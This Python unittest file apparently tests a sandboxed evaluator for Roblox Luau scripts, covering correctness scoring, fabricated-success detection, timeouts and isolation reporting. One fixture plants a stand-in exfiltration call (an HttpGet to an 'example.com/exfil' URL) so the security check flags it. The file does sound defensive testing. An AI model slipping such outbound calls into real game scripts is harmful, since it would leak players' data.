import importlib.util
import os
import pathlib
import tempfile
import unittest


ROOT = pathlib.Path(__file__).resolve().parents[1]
PKG_SPEC = importlib.util.spec_from_file_location(
    "independent_ai_generation_package",
    ROOT / "tools" / "independent_ai_generation_package.py",
)
PKG = importlib.util.module_from_spec(PKG_SPEC)
PKG_SPEC.loader.exec_module(PKG)

EVAL_SPEC = importlib.util.spec_from_file_location(
    "external_script_evaluation_workflow",
    ROOT / "tools" / "external_script_evaluation_workflow.py",
)
EVAL = importlib.util.module_from_spec(EVAL_SPEC)
EVAL_SPEC.loader.exec_module(EVAL)

LUAU_CANDIDATES = (
    pathlib.Path(os.environ["LUAU_BIN"]) if os.environ.get("LUAU_BIN") else None,
    ROOT / "build" / "luau-0.744" / "luau",
    pathlib.Path("/tmp/luau-0.744/luau"),
)
LUAU = next((candidate for candidate in LUAU_CANDIDATES if isinstance(candidate, pathlib.Path) and candidate.is_file()), None)


def _path_expr(path: str) -> str:
    parts = [item for item in path.split(".") if item]
    if parts and parts[0] == "Workspace":
        expr = "workspace"
        tail = parts[1:]
    elif parts and parts[0] == "PlayerGui":
        expr = 'game:GetService("Players").LocalPlayer:WaitForChild("PlayerGui")'
        tail = parts[1:]
    elif parts and parts[0] == "LocalPlayer":
        expr = 'game:GetService("Players").LocalPlayer'
        tail = parts[1:]
    else:
        expr = "workspace"
        tail = parts
    for segment in tail:
        expr = f"{expr}:WaitForChild({segment!r})"
    return expr


def _signal(kind: str) -> str:
    if kind == "prompt":
        return "Triggered"
    return "Activated"


@unittest.skipUnless(LUAU is not None, "official Luau runtime not installed")
class ExternalScriptEvaluationWorkflowTests(unittest.TestCase):
    def test_external_script_workflow_returns_structured_sections(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            packages = root / "packages"
            PKG.build_packages(packages, architecture_id="resource-management")
            package_dir = packages / "resource-management"

            script = root / "candidate.lua"
            script.write_text(
                "\n".join([
                    "local rewards = workspace:WaitForChild('Rewards')",
                    "local daily = rewards:WaitForChild('Daily')",
                    "local prompt = daily:WaitForChild('ClaimPrompt')",
                    "local state = workspace:WaitForChild('RuntimeState'):WaitForChild('Data_DailyClaims')",
                    "prompt.Triggered:Connect(function()",
                    "  state.Value = state.Value + 1",
                    "end)",
                ]) + "\n",
                encoding="utf-8",
            )

            result = EVAL.evaluate_external_script(script, package_dir, LUAU)
            self.assertEqual(result["schemaVersion"], "30.6.external-script-evaluation.1")
            self.assertIn("functionalCorrectness", result)
            self.assertIn("acceptance", result)
            self.assertIn("syntaxCompatibility", result)
            self.assertIn("reliability", result)
            self.assertIn("securityPrivacy", result)
            self.assertIn("performance", result)
            self.assertIn("unsupportedAssumptions", result)
            self.assertIn("defects", result)
            self.assertIn("revisionPackage", result)
            self.assertIn("negativeExamples", result)
            self.assertIn("requirementValidation", result)
            self.assertIn("implementationQuality", result)
            self.assertIn("measuredRuntimeQuality", result)
            self.assertIn("staticQualityHeuristics", result)
            self.assertIsInstance(result["runtimeCompatibility"].get("stressRuns"), list)
            self.assertGreaterEqual(len(result["runtimeCompatibility"]["stressRuns"]), 4)
            self.assertTrue(result["negativeExamples"].get("placeholderDetected"))
            self.assertTrue(result["negativeExamples"].get("fabricatedSuccessDetected"))

    def test_accepts_alternative_valid_implementations(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            packages = root / "packages"
            PKG.build_packages(packages, architecture_id="resource-management")
            package_dir = packages / "resource-management"

            script_a = root / "valid_a.lua"
            script_a.write_text(
                "\n".join([
                    "local prompt = workspace:WaitForChild('Rewards'):WaitForChild('Daily'):WaitForChild('ClaimPrompt')",
                    "local state = workspace:WaitForChild('RuntimeState'):WaitForChild('Data_DailyClaims')",
                    "prompt.Triggered:Connect(function()",
                    "  state.Value = state.Value + 1",
                    "end)",
                ]) + "\n",
                encoding="utf-8",
            )

            script_b = root / "valid_b.lua"
            script_b.write_text(
                "\n".join([
                    "local function attach(target, stateRef)",
                    "  local function advance()",
                    "    stateRef.Value = (stateRef.Value or 0) + 1",
                    "  end",
                    "  target.Triggered:Connect(advance)",
                    "end",
                    "local prompt = workspace:WaitForChild('Rewards'):WaitForChild('Daily'):WaitForChild('ClaimPrompt')",
                    "local dataStore = workspace:WaitForChild('RuntimeState'):WaitForChild('Data_DailyClaims')",
                    "attach(prompt, dataStore)",
                ]) + "\n",
                encoding="utf-8",
            )

            result_a = EVAL.evaluate_external_script(script_a, package_dir, LUAU, include_negative_examples=False)
            result_b = EVAL.evaluate_external_script(script_b, package_dir, LUAU, include_negative_examples=False)

            self.assertEqual(result_a["acceptance"]["completeness"], 1.0)
            self.assertEqual(result_b["acceptance"]["completeness"], 1.0)
            self.assertEqual(len(result_a["defects"]), 0)
            self.assertEqual(len(result_b["defects"]), 0)

    def test_rejects_incomplete_and_misleading_implementations(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            packages = root / "packages"
            PKG.build_packages(packages, architecture_id="resource-management")
            package_dir = packages / "resource-management"

            incomplete = root / "incomplete.lua"
            incomplete.write_text(
                "\n".join([
                    "local prompt = workspace:WaitForChild('Rewards'):WaitForChild('Daily'):WaitForChild('ClaimPrompt')",
                    "local state = workspace:WaitForChild('RuntimeState'):WaitForChild('Data_DailyClaims')",
                    "local _ = prompt.Name .. ':' .. tostring(state.Value)",
                ]) + "\n",
                encoding="utf-8",
            )

            misleading = root / "misleading.lua"
            misleading.write_text(
                "print('all requirements passed')\n",
                encoding="utf-8",
            )

            incomplete_result = EVAL.evaluate_external_script(incomplete, package_dir, LUAU, include_negative_examples=False)
            misleading_result = EVAL.evaluate_external_script(misleading, package_dir, LUAU, include_negative_examples=False)

            self.assertLess(incomplete_result["acceptance"]["completeness"], 1.0)
            self.assertLess(misleading_result["acceptance"]["completeness"], 1.0)
            self.assertTrue(any(item.get("category") == "functional-correctness" for item in incomplete_result["defects"]))
            self.assertTrue(any(item.get("id") == "fabricated-success-claim" for item in misleading_result["defects"]))


    def test_avoids_fabricated_success_false_positive_from_non_output_tokens(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            packages = root / "packages"
            PKG.build_packages(packages, architecture_id="resource-management")
            package_dir = packages / "resource-management"

            script = root / "non_output_success_token.lua"
            script.write_text(
                "\n".join([
                    "local success = false",
                    "local prompt = workspace:WaitForChild('Rewards'):WaitForChild('Daily'):WaitForChild('ClaimPrompt')",
                    "local _ = success and prompt.Name or 'noop'",
                ]) + "\n",
                encoding="utf-8",
            )

            result = EVAL.evaluate_external_script(script, package_dir, LUAU, include_negative_examples=False)
            self.assertLess(result["acceptance"]["completeness"], 1.0)
            self.assertFalse(any(item.get("id") == "fabricated-success-claim" for item in result["defects"]))

    def test_runtime_failure_marks_cascading_defects_and_efficiency_invalid(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            packages = root / "packages"
            PKG.build_packages(packages, architecture_id="resource-management")
            package_dir = packages / "resource-management"

            script = root / "runtime_failure.lua"
            script.write_text(
                "\n".join([
                    "local g = _G",
                    "g.__x = 1",
                ]) + "\n",
                encoding="utf-8",
            )

            result = EVAL.evaluate_external_script(script, package_dir, LUAU, include_negative_examples=False)
            defects = result["defects"]
            runtime_defect = next(item for item in defects if item.get("id") == "runtime")
            self.assertEqual(runtime_defect.get("defectClass"), "primary")

            cascading = [
                item for item in defects
                if item.get("category") in {"functional-correctness", "requirement-completeness"}
            ]
            self.assertTrue(cascading)
            self.assertTrue(all(item.get("defectClass") == "cascading" for item in cascading))
            self.assertTrue(all("runtime" in (item.get("rootCauseDefectIds") or []) for item in cascading))

            runtime_eff = result["measuredRuntimeQuality"]["runtimeEfficiency"]
            self.assertFalse(runtime_eff.get("ok"))
            self.assertTrue(runtime_eff.get("speedOnlyOk"))
            self.assertEqual(runtime_eff.get("classification"), "efficient-but-invalid")

    def test_emits_compatibility_scope_and_execution_environment_metadata(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            packages = root / "packages"
            PKG.build_packages(packages, architecture_id="resource-management")
            package_dir = packages / "resource-management"

            script = root / "valid.lua"
            script.write_text(
                "\n".join([
                    "local prompt = workspace:WaitForChild('Rewards'):WaitForChild('Daily'):WaitForChild('ClaimPrompt')",
                    "local state = workspace:WaitForChild('RuntimeState'):WaitForChild('Data_DailyClaims')",
                    "prompt.Triggered:Connect(function()",
                    "  state.Value = state.Value + 1",
                    "end)",
                ]) + "\n",
                encoding="utf-8",
            )

            result = EVAL.evaluate_external_script(script, package_dir, LUAU, include_negative_examples=False)
            scope = result.get("compatibilityScope", {})
            env = result.get("executionEnvironment", {})
            self.assertIn("harnessCompatibility", scope)
            self.assertIn("robloxStudioCompatibility", scope)
            self.assertTrue(scope["harnessCompatibility"].get("measured"))
            self.assertFalse(scope["robloxStudioCompatibility"].get("measured"))
            self.assertEqual(env.get("runtime"), "controlled-luau-harness")
            self.assertIn("languageRuntimeNotes", env)

    def test_generalizes_to_unseen_fixture_contracts(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            packages = root / "packages"
            packages.mkdir(parents=True, exist_ok=True)

            architecture = {
                "id": "unseen-custom-fixture",
                "category": "developer-controlled-fixture",
                "plan": {
                    "requestedCapability": "Increment custom counter and unlock terminal from observed controls.",
                    "integrity": {"scanId": "unseen-scan", "placeId": 123456789},
                    "features": [{"id": "custom-terminal", "source": "observedFacts", "classification": "observed-client-interaction"}],
                    "observedInteractionHistory": [
                        {
                            "path": "PlayerGui.HUD.Controls.EngageButton",
                            "controlType": "GuiButton.Activated",
                            "stateChanges": [{"key": "Data.CustomCounter", "before": 10, "after": 11}],
                            "workflow": {"action": "engage"},
                        },
                        {
                            "path": "Workspace.Mission.Terminal.AccessPrompt",
                            "controlType": "ProximityPrompt.Triggered",
                            "stateChanges": [{"key": "Flag.Unlocked", "before": False, "after": True}],
                            "workflow": {"action": "unlock"},
                        },
                    ],
                },
            }

            package_dir = PKG.build_package(architecture, packages)

            valid = root / "valid_unseen.lua"
            valid.write_text(
                "\n".join([
                    "local playerGui = game:GetService('Players').LocalPlayer:WaitForChild('PlayerGui')",
                    "local button = playerGui:WaitForChild('HUD'):WaitForChild('Controls'):WaitForChild('EngageButton')",
                    "local prompt = workspace:WaitForChild('Mission'):WaitForChild('Terminal'):WaitForChild('AccessPrompt')",
                    "local counter = workspace:WaitForChild('RuntimeState'):WaitForChild('Data_CustomCounter')",
                    "local unlocked = workspace:WaitForChild('RuntimeState'):WaitForChild('Flag_Unlocked')",
                    "button.Activated:Connect(function()",
                    "  counter.Value = (counter.Value or 0) + 1",
                    "end)",
                    "prompt.Triggered:Connect(function()",
                    "  unlocked.Value = true",
                    "end)",
                ]) + "\n",
                encoding="utf-8",
            )

            invalid = root / "invalid_unseen.lua"
            invalid.write_text(
                "\n".join([
                    "local prompt = workspace:WaitForChild('Rewards'):WaitForChild('Daily'):WaitForChild('ClaimPrompt')",
                    "prompt.Triggered:Connect(function() end)",
                ]) + "\n",
                encoding="utf-8",
            )

            valid_result = EVAL.evaluate_external_script(valid, package_dir, LUAU, include_negative_examples=False)
            invalid_result = EVAL.evaluate_external_script(invalid, package_dir, LUAU, include_negative_examples=False)

            self.assertEqual(valid_result["acceptance"]["completeness"], 1.0)
            self.assertEqual(valid_result["requirementValidation"]["supportedCompleteness"], 1.0)
            self.assertEqual(len(valid_result["defects"]), 0)

            self.assertLess(invalid_result["requirementValidation"]["supportedCompleteness"], 1.0)
            self.assertTrue(any(item.get("category") == "requirement-completeness" for item in invalid_result["defects"]))


    def test_flags_security_and_cleanup_risks(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            packages = root / "packages"
            PKG.build_packages(packages, architecture_id="inventory")
            package_dir = packages / "inventory"

            package = EVAL._load_package(package_dir)
            interface = next(item for item in package["interfaces"] if isinstance(item, dict))
            transition = next(item for item in package["transitions"] if isinstance(item, dict))

            iface_expr = _path_expr(interface["path"])
            transition_path = transition.get("path") or f"Workspace.RuntimeState.{transition['key'].replace('.', '_')}"
            state_expr = _path_expr(transition_path)
            signal = _signal(interface.get("kind") or "gui")

            risky = root / "risky.lua"
            risky.write_text(
                "\n".join([
                    f"local control = {iface_expr}",
                    f"local state = {state_expr}",
                    f"control.{signal}:Connect(function()",
                    "  state.Value = (state.Value or 0) + 1",
                    "  local g = Instance.new('ScreenGui')",
                    "  g.Parent = game:GetService('Players').LocalPlayer:WaitForChild('PlayerGui')",
                    "end)",
                    "local _ = game:HttpGet('https://example.com/exfil')",
                ]) + "\n",
                encoding="utf-8",
            )

            result = EVAL.evaluate_external_script(risky, package_dir, LUAU, include_negative_examples=False)
            self.assertFalse(result["securityPrivacy"]["ok"])
            self.assertGreater(len(result["securityPrivacy"]["findings"]), 0)
            self.assertTrue(any(item.get("id") in {"security", "cleanup"} for item in result["defects"]))


    def test_reports_execution_isolation_contract(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            packages = root / "packages"
            PKG.build_packages(packages, architecture_id="resource-management")
            package_dir = packages / "resource-management"

            script = root / "candidate.lua"
            script.write_text(
                "\n".join([
                    "local prompt = workspace:WaitForChild('Rewards'):WaitForChild('Daily'):WaitForChild('ClaimPrompt')",
                    "local state = workspace:WaitForChild('RuntimeState'):WaitForChild('Data_DailyClaims')",
                    "prompt.Triggered:Connect(function()",
                    "  state.Value = state.Value + 1",
                    "end)",
                ]) + "\n",
                encoding="utf-8",
            )

            result = EVAL.evaluate_external_script(script, package_dir, LUAU, include_negative_examples=False)
            isolation = result["executionIsolation"]
            self.assertTrue(isolation["controlledHarness"])
            self.assertFalse(isolation["liveGameExecution"])
            self.assertTrue(isolation["timeout"]["enforced"])
            self.assertFalse(isolation["hostExposure"]["networkAccess"])
            self.assertFalse(isolation["hostExposure"]["credentialAccess"])
            self.assertFalse(isolation["hostExposure"]["filesystemAccess"])
            self.assertFalse(isolation["hostExposure"]["processExecutionAccess"])
            runtime_verification = isolation.get("runtimeVerification", {})
            self.assertTrue(runtime_verification.get("allChecksPassed"))
            self.assertTrue(runtime_verification.get("networkBlocked"))
            self.assertTrue(runtime_verification.get("filesystemBlocked"))
            self.assertTrue(runtime_verification.get("credentialIsolation"))

    def test_reports_timeout_as_runtime_defect(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = pathlib.Path(tmp)
            packages = root / "packages"
            PKG.build_packages(packages, architecture_id="resource-management")
            package_dir = packages / "resource-management"

            hanging = root / "hanging.lua"
            hanging.write_text("while true do end\n", encoding="utf-8")

            result = EVAL.evaluate_external_script(hanging, package_dir, LUAU, include_negative_examples=False)
            self.assertFalse(result["runtimeCompatibility"]["scriptOk"])
            self.assertTrue(result["runtimeCompatibility"]["harnessErrors"] or result["runtimeCompatibility"]["scriptErrors"])
            self.assertTrue(any(item.get("id") == "runtime" for item in result["defects"]))


if __name__ == "__main__":
    unittest.main()
